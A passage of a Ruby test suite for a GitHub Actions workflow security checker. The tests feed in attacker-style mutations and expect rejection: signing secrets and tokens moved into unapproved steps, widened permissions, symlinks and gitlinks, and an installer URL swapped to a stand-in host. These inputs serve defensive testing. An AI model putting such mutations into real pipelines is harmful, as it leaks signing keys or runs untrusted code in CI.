      write_action_manifest(root, "actions/fixture/action.yml", name: "changed")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "worktree differs from the Git index under local action $/actions/fixture"
    end
  end

  def test_repository_check_rejects_local_action_symlinks
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_action_manifest(root, "target-action.yml")
      FileUtils.mkdir_p(File.join(root, "actions/fixture"))
      File.symlink("../../target-action.yml", File.join(root, "actions/fixture/action.yml"))
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "local action $/actions/fixture contains symlink"
      assert_error errors, "local action manifest \"actions/fixture/action.yml\" is not a regular file"
    end
  end

  def test_repository_check_rejects_nested_repositories_in_local_actions
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_action_manifest(root, "actions/fixture/action.yml")
      git_commit(root)
      nested_head = git(root, "rev-parse", "HEAD").strip
      git(root, "update-index", "--add", "--cacheinfo", "160000,#{nested_head},actions/fixture/vendor")
      git(root, "commit", "--quiet", "-m", "add nested repository")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "local action $/actions/fixture contains nested repository"
    end
  end

  def test_repository_check_rejects_ambiguous_local_action_manifests
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_action_manifest(root, "actions/fixture/action.yml")
      write_action_manifest(root, "actions/fixture/action.yaml")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "local action $/actions/fixture has both action.yml and action.yaml"
    end
  end

  def test_repository_check_rejects_risky_worktree_with_safe_head_and_index
    with_git_repository do |root|
      write_yaml(root, ".github/workflows/fixture.yml", EVIL_WORKFLOW)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "worktree differs from the Git index under .github"
      assert_error errors, "uses pull_request_target"
    end
  end

  def test_repository_check_rejects_safe_worktree_with_risky_index
    with_git_repository do |root|
      write_yaml(root, ".github/workflows/fixture.yml", EVIL_WORKFLOW)
      git(root, "add", "--", ".github/workflows/fixture.yml")
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "Git index differs from HEAD under .github"
      assert_error errors, "worktree differs from the Git index under .github"
    end
  end

  def test_repository_check_reads_risky_head_after_attacker_rewrites_worktree_safe
    with_git_repository(workflow: EVIL_WORKFLOW) do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, ".github/workflows/fixture.yml uses pull_request_target"
      assert_error errors, "worktree differs from the Git index under .github"
    end
  end

  def test_repository_check_rejects_untracked_hidden_workflow_with_unusual_name
    with_git_repository do |root|
      write_yaml(root, ".github/workflows/.hidden\nname.yml", base_workflow)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "worktree contains untracked files under .github"
    end
  end

  def test_repository_check_rejects_deleted_workflow
    with_git_repository do |root|
      File.unlink(File.join(root, ".github/workflows/fixture.yml"))

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "worktree differs from the Git index under .github"
      assert_error errors, ".github/workflows contains no workflow files"
    end
  end

  def test_repository_check_rejects_committed_symlink
    with_git_repository do |root|
      write_yaml(root, "outside.yml", base_workflow)
      File.symlink("../../outside.yml", File.join(root, ".github/workflows/linked.yml"))
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, ".github/workflows/linked.yml\" has unsupported Git mode 120000"
      assert_error errors, ".github/workflows/linked.yml is a symlink"
    end
  end

  def test_repository_check_rejects_committed_gitlink
    with_git_repository do |root|
      head = git(root, "rev-parse", "HEAD").strip
      git(root, "update-index", "--add", "--cacheinfo", "160000,#{head},.github/vendor")
      git(root, "commit", "--quiet", "-m", "add gitlink")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, ".github/vendor\" has unsupported Git mode 160000 and type commit"
    end
  end

  def test_repository_check_rejects_sparse_checkout
    with_git_repository do |root|
      git(root, "config", "core.sparseCheckout", "true")

      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "sparse checkout is not supported"
    end
  end

  def test_repository_check_ignores_alternate_index_environment
    with_git_repository do |root|
      alternate_index = File.join(root, "safe-index")
      FileUtils.cp(File.join(root, ".git/index"), alternate_index)
      write_yaml(root, ".github/workflows/fixture.yml", EVIL_WORKFLOW)
      git(root, "add", "--", ".github/workflows/fixture.yml")
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)

      original_index = ENV["GIT_INDEX_FILE"]
      ENV["GIT_INDEX_FILE"] = alternate_index
      errors = RepositoryWorkflowSecurityChecker.new(root).check

      assert_error errors, "Git index differs from HEAD under .github"
    ensure
      ENV["GIT_INDEX_FILE"] = original_index
    end
  end

  def test_repository_check_rejects_repository_root_replacement
    with_git_repository do |root|
      moved = "#{root}-moved"
      checker = RepositoryWorkflowSecurityChecker.new(root)
      trace = TracePoint.new(:call) do |event|
        next unless event.defined_class == RepositoryWorkflowSecurityChecker
        next unless event.method_id == :committed_yaml_sources

        trace.disable
        File.rename(root, moved)
        Dir.mkdir(root)
      end

      errors = trace.enable { checker.check }

      assert_error errors, "repository root changed or was replaced"
    ensure
      trace&.disable
      FileUtils.rm_rf(root) if File.exist?(root)
      File.rename(moved, root) if moved && File.exist?(moved)
    end
  end

  RELEASE_TRIGGER = "on:\n  push:\n    tags:\n      - \"v*\"\n"
  RELEASE_X86_BUILD = "      - run: ./scripts/release-build.sh x86_64\n"
  RELEASE_X86_SIGN = "      - run: ./scripts/release-sign.sh x86_64\n"
  RELEASE_PUBLISH_PERMISSIONS = "    permissions:\n      contents: write\n      id-token: write\n      attestations: write\n"
  RELEASE_PUBLISH_RUN = "      - run: ./scripts/release-publish.sh\n        env:\n          GH_TOKEN: ${{ github.token }}\n"
  RELEASE_SIGNING_ENV = "        env:\n          SECUREBOOT_DB_KEY: ${{ secrets.SECUREBOOT_DB_KEY }}\n" \
                        "          SECUREBOOT_PCR_KEY: ${{ secrets.SECUREBOOT_PCR_KEY }}\n"
  RELEASE_PUBLISH_NEEDS = "    needs: [image-x86_64, image-aarch64, ctl-x86_64-linux, ctl-aarch64-linux, ctl-macos, desktop-macos]\n"
  RELEASE_CTL_LINUX_JOB = "  ctl-x86_64-linux:\n    runs-on: ubuntu-24.04\n    timeout-minutes: 60\n"
  RELEASE_CTL_MACOS_JOB = "  ctl-macos:\n    runs-on: macos-15\n    environment: release\n    timeout-minutes: 60\n"
  RELEASE_CTL_SIGN = "      - run: ./scripts/release-ctl-sign.sh\n"
  RELEASE_DESKTOP_JOB = "  desktop-macos:\n    runs-on: macos-15\n    environment: release\n    timeout-minutes: 120\n"
  RELEASE_DESKTOP_BUILD = "      - run: ./scripts/release-desktop.sh\n"
  RELEASE_DESKTOP_SIGN = "      - run: ./scripts/release-desktop-sign.sh\n"
  RELEASE_CTL_SIGNING_ENV = "        env:\n" \
                            "          APPLE_DEVELOPER_ID_P12: ${{ secrets.APPLE_DEVELOPER_ID_P12 }}\n" \
                            "          APPLE_DEVELOPER_ID_PASSWORD: ${{ secrets.APPLE_DEVELOPER_ID_PASSWORD }}\n" \
                            "          APPLE_NOTARY_KEY: ${{ secrets.APPLE_NOTARY_KEY }}\n" \
                            "          APPLE_NOTARY_KEY_ID: ${{ secrets.APPLE_NOTARY_KEY_ID }}\n" \
                            "          APPLE_NOTARY_ISSUER_ID: ${{ secrets.APPLE_NOTARY_ISSUER_ID }}\n"
  RELEASE_CTL_LINUX_BUILD = "      - run: ./scripts/release-ctl.sh x86_64-unknown-linux-musl\n"
  RELEASE_CTL_MACOS_BUILDS = "      - run: ./scripts/release-ctl.sh aarch64-apple-darwin\n" \
                             "      - run: ./scripts/release-ctl.sh x86_64-apple-darwin\n"

  def test_committed_release_workflow_passes
    assert_empty check_release(release_workflow)
  end

  def test_release_policy_matches_the_committed_release_workflow
    root = Psych.parse(release_workflow).root
    checker = WorkflowSecurityChecker.new(Dir.pwd)

    assert checker.send(:yaml_node_matches_policy?, root, WorkflowSecurityChecker::RELEASE_WORKFLOW_POLICY)
  end

  def test_release_trigger_is_rejected_outside_release_yml
    shapes = [
      '{ push: { tags: ["v*"] } }',
      '{ push: { branches: [main], tags: ["v*"] } }',
      '{ push: { branches: [main] }, pull_request: { branches: [main] }, release: { types: [published] } }'
    ]
    shapes.each do |shape|
      assert_error check(base_workflow(on: shape)), "workflow trigger must be exactly push with branches: [main]"
      assert_error check_ci(base_workflow(on: shape)), "workflow trigger must be exactly push with branches: [main]"
    end

    %w[release.yaml Release.yml release-v2.yml].each do |name|
      errors = check_tree { |root| write_yaml(root, ".github/workflows/#{name}", release_workflow) }

      assert_error errors, "workflow trigger must be exactly push with branches: [main]"
      assert_error errors, "environment is allowed only as environment: release"
      assert_error errors, "actions/upload-artifact is approved only in .github/workflows/release.yml"
      assert_error errors, "permission scope \"id-token\" is outside the top-level policy"
      assert_error errors, 'environment variable "SECUREBOOT_DB_KEY" must not use expressions'
      assert_error errors, "release-sign.sh invocation is outside the approved workflow command policy"
    end
  end

  def test_release_workflow_accepts_only_the_exact_tag_trigger
    triggers = [
      "on:\n  push:\n    branches: [main]\n",
      "on:\n  push:\n    tags: [\"*\"]\n",
      "on:\n  push:\n    tags: [\"v*\", \"release-*\"]\n",
      "on:\n  push:\n    tags: [\"v*\"]\n    branches: [main]\n",
      "on:\n  push:\n    tags: [\"v*\"]\n  pull_request:\n    branches: [main]\n",
      "on:\n  push:\n    tags: [\"v*\"]\n  workflow_dispatch: {}\n",
      "on:\n  push:\n    tags-ignore: [\"x*\"]\n",
      "on: [push]\n",
      "on: push\n"
    ]
    triggers.each do |trigger|
      errors = check_release(mutate_release(RELEASE_TRIGGER, trigger))
      assert_error errors, 'workflow trigger must be exactly push with tags: ["v*"]'
    end
  end

  def test_release_workflow_must_match_the_reviewed_shape_exactly
    cases = {
      "extra step" => [RELEASE_X86_BUILD, RELEASE_X86_BUILD + "      - run: ./scripts/release-runner-setup.sh\n"],
      "missing step" => [RELEASE_X86_BUILD, ""],
      "reordered steps" => [RELEASE_X86_BUILD + RELEASE_X86_SIGN, RELEASE_X86_SIGN + RELEASE_X86_BUILD],
      "missing timeout" => ["    timeout-minutes: 360\n", ""],
      "missing environment" => ["    environment: release\n", ""],
      "extra job key" => ["  publish:\n", "  publish:\n    continue-on-error: true\n"],
      "extra step key" => [RELEASE_X86_BUILD, RELEASE_X86_BUILD + "        working-directory: .\n"],
      "swapped artifact" => ["          name: image-x86_64\n", "          name: image-aarch64\n"],
      "missing needs" => [RELEASE_PUBLISH_NEEDS, ""],
      "publish skips a ctl job" => [RELEASE_PUBLISH_NEEDS, "    needs: [image-x86_64, image-aarch64, ctl-x86_64-linux, ctl-aarch64-linux, ctl-macos]\n"],
      "renamed workflow" => ["name: release\n", "name: release images\n"]
    }
    cases.each do |label, (original, replacement)|
      errors = check_release(mutate_release(original, replacement))
      assert_error errors, "release.yml must match the reviewed release workflow exactly"
      refute_empty errors, label
    end

    extra_job = release_workflow + "\n  extra:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: ./scripts/release-runner-setup.sh\n"
    assert_error check_release(extra_job), "release.yml must match the reviewed release workflow exactly"
  end

  def test_release_ctl_jobs_must_match_the_reviewed_shape_exactly
    cases = {
      "missing mac target" => [RELEASE_CTL_MACOS_BUILDS, "      - run: ./scripts/release-ctl.sh aarch64-apple-darwin\n"],
      "reordered mac targets" => [RELEASE_CTL_MACOS_BUILDS, RELEASE_CTL_MACOS_BUILDS.lines.reverse.join],
      "mac target on linux job" => [RELEASE_CTL_LINUX_BUILD, "      - run: ./scripts/release-ctl.sh x86_64-apple-darwin\n"],
      "extra ctl step" => [RELEASE_CTL_LINUX_BUILD, RELEASE_CTL_LINUX_BUILD + "      - run: ./scripts/release-runner-setup.sh\n"],
      "extra ctl step key" => [RELEASE_CTL_LINUX_BUILD, RELEASE_CTL_LINUX_BUILD + "        working-directory: .\n"],
      "ctl needs" => [RELEASE_CTL_LINUX_JOB, RELEASE_CTL_LINUX_JOB + "    needs: [image-x86_64]\n"],
      "ctl timeout" => [RELEASE_CTL_MACOS_JOB, RELEASE_CTL_MACOS_JOB.sub("60", "360")],
      "swapped ctl artifact" => ["          name: ctl-x86_64-linux\n", "          name: ctl-macos\n"],
      "image artifact on ctl job" => ["          name: ctl-macos\n", "          name: image-aarch64\n"],
      "ctl checkout credentials" => [
        RELEASE_CTL_LINUX_JOB + "    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n        with:\n          persist-credentials: false\n",
        RELEASE_CTL_LINUX_JOB + "    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n"
      ],
      "renamed ctl job" => ["  ctl-macos:\n", "  ctl-darwin:\n"]
    }
    cases.each do |label, (original, replacement)|
      errors = check_release(mutate_release(original, replacement))
      assert errors.any? { |error| error.include?("release.yml must match the reviewed release workflow exactly") },
             "#{label}:\n#{errors.join("\n")}"
    end
  end

  def test_release_ctl_jobs_cannot_use_environments_secrets_or_write_permissions
    environment = mutate_release(RELEASE_CTL_LINUX_JOB, RELEASE_CTL_LINUX_JOB + "    environment: release\n")
    assert_error check_release(environment),
                 'job "ctl-x86_64-linux" environment is allowed only as environment: release on the image-x86_64, image-aarch64, ctl-macos and desktop-macos jobs'

    [
      [RELEASE_CTL_LINUX_BUILD, RELEASE_CTL_LINUX_BUILD + RELEASE_SIGNING_ENV],
      [RELEASE_CTL_LINUX_BUILD, "#{RELEASE_CTL_LINUX_BUILD}        env:\n          GH_TOKEN: ${{ github.token }}\n"],
      [RELEASE_CTL_MACOS_JOB, "#{RELEASE_CTL_MACOS_JOB}    env:\n      SECUREBOOT_DB_KEY: ${{ secrets.SECUREBOOT_DB_KEY }}\n"]
    ].each do |original, replacement|
      errors = check_release(mutate_release(original, replacement))
      assert errors.any? { |error| error.include?("must not use expressions") }, "#{replacement}:\n#{errors.join("\n")}"
      assert_error errors, "expression references secrets or a token outside the approved release signing and publish steps"
    end

    permissions = mutate_release(RELEASE_CTL_MACOS_JOB, RELEASE_CTL_MACOS_JOB + RELEASE_PUBLISH_PERMISSIONS)
    assert_error check_release(permissions), 'job "ctl-macos" permission contents: write exceeds top-level contents: read'
  end

  def test_release_ctl_macos_signing_is_limited_to_its_sign_step
    cases = {
      "missing environment" => [RELEASE_CTL_MACOS_JOB, RELEASE_CTL_MACOS_JOB.sub("    environment: release\n", "")],
      "missing sign step" => [RELEASE_CTL_SIGN + RELEASE_CTL_SIGNING_ENV, ""],
      "sign before build" => [
        RELEASE_CTL_MACOS_BUILDS + RELEASE_CTL_SIGN + RELEASE_CTL_SIGNING_ENV,
        RELEASE_CTL_SIGN + RELEASE_CTL_SIGNING_ENV + RELEASE_CTL_MACOS_BUILDS
      ],
      "missing secret" => [
        "          APPLE_NOTARY_ISSUER_ID: ${{ secrets.APPLE_NOTARY_ISSUER_ID }}\n", ""
      ],
      "extra secret" => [
        RELEASE_CTL_SIGNING_ENV,
        RELEASE_CTL_SIGNING_ENV + "          SECUREBOOT_DB_KEY: ${{ secrets.SECUREBOOT_DB_KEY }}\n"
      ],
      "sign on linux" => [RELEASE_CTL_LINUX_BUILD, RELEASE_CTL_LINUX_BUILD + RELEASE_CTL_SIGN]
    }
    cases.each do |label, (original, replacement)|
      errors = check_release(mutate_release(original, replacement))
      assert errors.any? { |error| error.include?("release.yml must match the reviewed release workflow exactly") },
             "#{label}:\n#{errors.join("\n")}"
    end

    moved = mutate_release(
      RELEASE_CTL_MACOS_BUILDS + RELEASE_CTL_SIGN + RELEASE_CTL_SIGNING_ENV,
      RELEASE_CTL_MACOS_BUILDS.sub("x86_64-apple-darwin\n", "x86_64-apple-darwin\n#{RELEASE_CTL_SIGNING_ENV}") + RELEASE_CTL_SIGN
    )
    assert_error check_release(moved),
                 "expression references secrets or a token outside the approved release signing and publish steps"

    linux = mutate_release(RELEASE_CTL_LINUX_BUILD, RELEASE_CTL_LINUX_BUILD + RELEASE_CTL_SIGN + RELEASE_CTL_SIGNING_ENV)
    assert_error check_release(linux),
                 "expression references secrets or a token outside the approved release signing and publish steps"

    assert_error check(workflow_with_run(run: "./scripts/release-ctl-sign.sh")),
                 "release-ctl-sign.sh invocation is outside the approved workflow command policy"
  end

  def test_release_desktop_job_must_match_the_reviewed_shape_exactly
    cases = {
      "missing environment" => [RELEASE_DESKTOP_JOB, RELEASE_DESKTOP_JOB.sub("    environment: release\n", "")],
      "other runner" => [RELEASE_DESKTOP_JOB, RELEASE_DESKTOP_JOB.sub("macos-15", "macos-14")],
      "longer timeout" => [RELEASE_DESKTOP_JOB, RELEASE_DESKTOP_JOB.sub("120", "360")],
      "missing build" => [RELEASE_DESKTOP_BUILD, ""],
      "sign before build" => [
        RELEASE_DESKTOP_BUILD + RELEASE_DESKTOP_SIGN + RELEASE_CTL_SIGNING_ENV,
        RELEASE_DESKTOP_SIGN + RELEASE_CTL_SIGNING_ENV + RELEASE_DESKTOP_BUILD
      ],
      "unsigned" => [RELEASE_DESKTOP_SIGN + RELEASE_CTL_SIGNING_ENV, ""],
      "ctl artifact" => ["          name: desktop-macos\n", "          name: ctl-macos\n"],
      "write permissions" => [RELEASE_DESKTOP_JOB, RELEASE_DESKTOP_JOB + RELEASE_PUBLISH_PERMISSIONS]
    }
    cases.each do |label, (original, replacement)|
      errors = check_release(mutate_release(original, replacement))
      assert errors.any? { |error| error.include?("release.yml must match the reviewed release workflow exactly") },
             "#{label}:\n#{errors.join("\n")}"
    end

    build_secrets = mutate_release(
      RELEASE_DESKTOP_BUILD + RELEASE_DESKTOP_SIGN + RELEASE_CTL_SIGNING_ENV,
      RELEASE_DESKTOP_BUILD + RELEASE_CTL_SIGNING_ENV + RELEASE_DESKTOP_SIGN
    )
    assert_error check_release(build_secrets),
                 "expression references secrets or a token outside the approved release signing and publish steps"

    %w[release-desktop.sh release-desktop-sign.sh].each do |script|
      assert_error check(workflow_with_run(run: "./scripts/#{script}")),
                   "#{script} invocation is outside the approved workflow command policy"
    end
  end

  def test_release_environment_is_limited_to_release_image_jobs
    elsewhere = workflow_with_run(job_lines: ["environment: release"])
    assert_error check(elsewhere), 'job "test" environment is allowed only as environment: release'
    assert_error check_ci(elsewhere), 'job "test" environment is allowed only as environment: release'

    cases = [
      ["    environment: release\n", "    environment: production\n"],
      ["    environment: release\n", "    environment: { name: release }\n"],
      ["    environment: release\n", "    environment: ${{ github.ref_name }}\n"],
      ["  publish:\n", "  publish:\n    environment: release\n"],
      [RELEASE_CTL_MACOS_JOB, RELEASE_CTL_MACOS_JOB.sub("environment: release", "environment: production")]
    ]
    cases.each do |original, replacement|
      errors = check_release(mutate_release(original, replacement))
      assert_error errors, "environment is allowed only as environment: release on the image-x86_64, image-aarch64, ctl-macos and desktop-macos jobs"
    end
  end

  def test_release_write_permissions_are_limited_to_the_publish_job
    publish_permissions = ["permissions:", "  contents: write", "  id-token: write", "  attestations: write"]
    assert_error check(workflow_with_run(job_lines: publish_permissions)), "contents: write exceeds top-level contents: read"
    assert_error check(workflow_with_run(job_lines: publish_permissions)), 'permission scope "id-token" is outside the top-level policy'

    image_permissions = mutate_release("    environment: release\n", "    environment: release\n#{RELEASE_PUBLISH_PERMISSIONS}")
    assert_error check_release(image_permissions), 'job "image-x86_64" permission contents: write exceeds top-level contents: read'

    wider = mutate_release(RELEASE_PUBLISH_PERMISSIONS, "#{RELEASE_PUBLISH_PERMISSIONS}      packages: write\n")
    assert_error check_release(wider), 'job "publish" permission scope "packages" is outside the top-level policy'

    partial = mutate_release(RELEASE_PUBLISH_PERMISSIONS, "    permissions:\n      contents: write\n")
    assert_error check_release(partial), 'job "publish" permission contents: write exceeds top-level contents: read'

    shorthand = mutate_release(RELEASE_PUBLISH_PERMISSIONS, "    permissions: write-all\n")
    assert_error check_release(shorthand), 'job "publish" permissions must not use write-all'

    top_level = mutate_release("permissions:\n  contents: read\n", "permissions:\n  contents: write\n")
    assert_error check_release(top_level), "top-level permissions must contain only contents: read"
  end

  def test_release_signing_secrets_are_limited_to_the_sign_steps
    other_workflow = workflow_with_run(
      run: "./scripts/release-sign.sh x86_64",
      job_lines: ["environment: release"],
      step_lines: RELEASE_SIGNING_ENV.lines.map { |line| line.delete_prefix("        ").chomp }
    )
    errors = check(other_workflow)
    assert_error errors, 'environment variable "SECUREBOOT_DB_KEY" must not use expressions'
    assert_error errors, "expression references secrets or a token outside the approved release signing and publish steps"

    cases = {
      "build step" => [RELEASE_X86_BUILD, RELEASE_X86_BUILD + RELEASE_SIGNING_ENV],
      "job env" => ["    timeout-minutes: 360\n", "    timeout-minutes: 360\n    env:\n      SECUREBOOT_DB_KEY: ${{ secrets.SECUREBOOT_DB_KEY }}\n"],
      "workflow env" => ["jobs:\n", "env:\n  SECUREBOOT_DB_KEY: ${{ secrets.SECUREBOOT_DB_KEY }}\njobs:\n"],
      "publish step" => [RELEASE_PUBLISH_RUN, RELEASE_PUBLISH_RUN + "          SECUREBOOT_DB_KEY: ${{ secrets.SECUREBOOT_DB_KEY }}\n"],
      "renamed variable" => ["          SECUREBOOT_DB_KEY: ${{", "          SIGNING_KEY: ${{"],
      "other secret" => ["secrets.SECUREBOOT_DB_KEY }}", "secrets.GITHUB_TOKEN }}"],
      "swapped secrets" => ["SECUREBOOT_DB_KEY: ${{ secrets.SECUREBOOT_DB_KEY }}", "SECUREBOOT_DB_KEY: ${{ secrets.SECUREBOOT_PCR_KEY }}"],
      "extra sign step key" => [RELEASE_X86_SIGN, "#{RELEASE_X86_SIGN}        shell: bash\n"],
      "wrong arch on sign step" => [RELEASE_X86_SIGN, "      - run: ./scripts/release-sign.sh aarch64\n"]
    }
    cases.each do |label, (original, replacement)|
      errors = check_release(mutate_release(original, replacement))
      assert errors.any? { |error| error.include?("must not use expressions") }, "#{label}:\n#{errors.join("\n")}"
    end
  end

  def test_credential_expressions_outside_env_are_rejected
    step_condition = mutate_release(RELEASE_X86_BUILD, "#{RELEASE_X86_BUILD}        if: secrets.SECUREBOOT_DB_KEY != ''\n")
    assert_error check_release(step_condition),
                 "expression references secrets or a token outside the approved release signing and publish steps"

    [
      ["name: ${{ secrets.SECUREBOOT_DB_KEY }}"],
      ["if: ${{ github.token != '' }}"],
      ["if: SECRETS.SECUREBOOT_DB_KEY"],
      ["timeout-minutes: ${{ secrets['SECUREBOOT_DB_KEY'] }}"]
    ].each do |step_lines|
      errors = check(workflow_with_run(step_lines: step_lines))
      assert_error errors, "expression references secrets or a token outside the approved release signing and publish steps"
    end

    job_condition = check(workflow_with_run(job_lines: ["if: github.token"]))
    assert_error job_condition, "expression references secrets or a token outside the approved release signing and publish steps"

    assert_empty check(workflow_with_run(job_lines: ["if: github.event_name == 'pull_request'"]))
  end

  def test_github_token_is_limited_to_the_release_publish_step
    other_workflow = workflow_with_run(
      run: "./scripts/release-publish.sh",
      step_lines: ["env:", "  GH_TOKEN: ${{ github.token }}"]
    )
    errors = check(other_workflow)
    assert_error errors, 'environment variable "GH_TOKEN" must not use expressions'
    assert_error errors, "release-publish.sh invocation is outside the approved workflow command policy"

    cases = [
      [RELEASE_X86_SIGN, "#{RELEASE_X86_SIGN}        env:\n          GH_TOKEN: ${{ github.token }}\n"],
      [RELEASE_X86_BUILD, "#{RELEASE_X86_BUILD}        env:\n          GH_TOKEN: ${{ github.token }}\n"],
      ["GH_TOKEN: ${{ github.token }}", "GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}"],
      ["GH_TOKEN: ${{ github.token }}", "GITHUB_TOKEN: ${{ github.token }}"],
      ["        env:\n          GH_TOKEN", "        name: publish\n        env:\n          GH_TOKEN"]
    ]
    cases.each do |original, replacement|
      errors = check_release(mutate_release(original, replacement))
      assert errors.any? { |error| error.include?("must not use expressions") }, "#{replacement}:\n#{errors.join("\n")}"
    end
  end

  def test_release_actions_are_limited_to_release_yml
    {
      "cachix/install-nix-action@382a9ed9481c7c1f94f68b72ef105b3417c73877 # v32.1.0" => nil,
      "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2" =>
        "{ name: image-x86_64, path: dist/, if-no-files-found: error }",
      "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2" =>
        "{ path: dist, merge-multiple: true }",
      "actions/attest-build-provenance@4d101475d8b20a2381f78447822ac1eab6504dd8 # v4.2.2" =>
        "{ subject-path: dist/* }"
    }.each do |uses, with|
      identity = uses[/\A[^@]+/]
      step = "      - uses: #{uses}\n"
      step += "        with: #{with}\n" if with
      workflow = <<~YAML
        name: release actions elsewhere
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
      YAML
      [check(workflow + step), check_ci(workflow + step)].each do |errors|
        assert_error errors, "#{identity} is approved only in .github/workflows/release.yml"
      end
    end
  end

  def test_release_action_inputs_are_exact
    cases = [
      ["          name: image-x86_64\n", "          name: image-other\n", "actions/upload-artifact must set exactly"],
      ["          name: ctl-macos\n", "          name: ctl-windows\n", "actions/upload-artifact must set exactly"],
      ["          path: dist/\n          if", "          path: .\n          if", "actions/upload-artifact must set exactly"],
      ["if-no-files-found: error\n", "if-no-files-found: warn\n", "actions/upload-artifact must set exactly"],
      ["if-no-files-found: error\n", "if-no-files-found: error\n          retention-days: 90\n", 'actions/upload-artifact input "retention-days" is not allowed'],
      ["          name: image-x86_64\n", "          name: ${{ github.ref_name }}\n", 'actions/upload-artifact input "name" uses an unapproved expression'],
      ["          merge-multiple: true\n", "          merge-multiple: true\n          github-token: ${{ github.token }}\n", 'actions/download-artifact input "github-token" is not allowed'],
      ["          merge-multiple: true\n", "          merge-multiple: true\n          run-id: \"1\"\n", 'actions/download-artifact input "run-id" is not allowed'],
      ["          path: dist\n", "          path: ..\n", "actions/download-artifact must set exactly"],
      ["subject-path: dist/*\n", "subject-path: \"**\"\n", "actions/attest-build-provenance must set exactly"],
      ["subject-path: dist/*\n", "subject-path: dist/*\n          push-to-registry: true\n", 'actions/attest-build-provenance input "push-to-registry" is not allowed'],
      [
        "# v32.1.0\n      - run: ./scripts/release-build.sh x86_64\n",
        "# v32.1.0\n        with: { install_url: https://example.invalid/install }\n      - run: ./scripts/release-build.sh x86_64\n",
        "cachix/install-nix-action does not allow a with mapping"
      ],
      ["install-nix-action@382a9ed9481c7c1f94f68b72ef105b3417c73877", "install-nix-action@#{"a" * 40}", "cachix/install-nix-action must use approved commit SHA"],
      ["# v7.0.2\n", "# v7.0.1\n", 'actions/upload-artifact version annotation must be exactly "v7.0.2"']
    ]
    cases.each do |original, replacement, message|
      assert_error check_release(mutate_release(original, replacement)), message
    end
  end

  def test_release_run_commands_are_scoped_to_release_yml
    RunCommandScanner::RELEASE_WORKFLOW_COMMANDS.each do |command|
      errors = check(workflow_with_run(run: command.join(" ")))
      assert_error errors, "invocation is outside the approved workflow command policy"
    end

    [
      [RELEASE_X86_BUILD, "      - run: ./scripts/release-build.sh riscv64\n"],
      [RELEASE_X86_BUILD, "      - run: cargo test --workspace\n"],
      [RELEASE_X86_BUILD, "      - run: ./scripts/release-build.sh x86_64 --debug\n"],
      [RELEASE_X86_BUILD, "      - run: ./scripts/release-build.sh x86_64 && ./scripts/release-publish.sh\n"],
      [RELEASE_CTL_LINUX_BUILD, "      - run: ./scripts/release-ctl.sh x86_64-unknown-linux-gnu\n"],
      [RELEASE_CTL_LINUX_BUILD, "      - run: ./scripts/release-ctl.sh x86_64-unknown-linux-musl --debug\n"],
      [RELEASE_CTL_LINUX_BUILD, "      - run: ./scripts/release-ctl.sh\n"],
      [RELEASE_CTL_LINUX_BUILD, "      - run: sudo apt-get install -y musl-tools\n"]
    ].each do |original, replacement|
      errors = check_release(mutate_release(original, replacement))
      assert_error errors, "cannot safely interpret run command"
    end
  end

  def test_arm_runner_is_limited_to_the_release_aarch64_job
    assert_error check(workflow_with_run(runs_on: "ubuntu-24.04-arm")), 'runner OS cannot be determined from runs-on "ubuntu-24.04-arm"'

    [
      ["  image-x86_64:\n    runs-on: ubuntu-24.04\n", "  image-x86_64:\n    runs-on: ubuntu-24.04-arm\n"],
      ["  publish:\n#{RELEASE_PUBLISH_NEEDS}    runs-on: ubuntu-24.04\n",
       "  publish:\n#{RELEASE_PUBLISH_NEEDS}    runs-on: ubuntu-24.04-arm\n"],
      [RELEASE_CTL_LINUX_JOB, RELEASE_CTL_LINUX_JOB.sub("ubuntu-24.04", "ubuntu-24.04-arm")],
      [RELEASE_CTL_MACOS_JOB, RELEASE_CTL_MACOS_JOB.sub("macos-15", "ubuntu-24.04-arm")]
    ].each do |original, replacement|
      errors = check_release(mutate_release(original, replacement))
      assert_error errors, 'runner OS cannot be determined from runs-on "ubuntu-24.04-arm"'
    end
  end

  def test_macos_15_runner_is_limited_to_the_release_ctl_macos_job
    assert_error check(workflow_with_run(runs_on: "macos-15")), 'runner OS cannot be determined from runs-on "macos-15"'
    assert_error check_ci(workflow_with_run(runs_on: "macos-15")), 'runner OS cannot be determined from runs-on "macos-15"'

    [
      ["  image-x86_64:\n    runs-on: ubuntu-24.04\n", "  image-x86_64:\n    runs-on: macos-15\n"],
      ["  publish:\n#{RELEASE_PUBLISH_NEEDS}    runs-on: ubuntu-24.04\n",
       "  publish:\n#{RELEASE_PUBLISH_NEEDS}    runs-on: macos-15\n"],
      [RELEASE_CTL_LINUX_JOB, RELEASE_CTL_LINUX_JOB.sub("ubuntu-24.04", "macos-15")]
    ].each do |original, replacement|
      errors = check_release(mutate_release(original, replacement))
      assert_error errors, 'runner OS cannot be determined from runs-on "macos-15"'
    end
  end

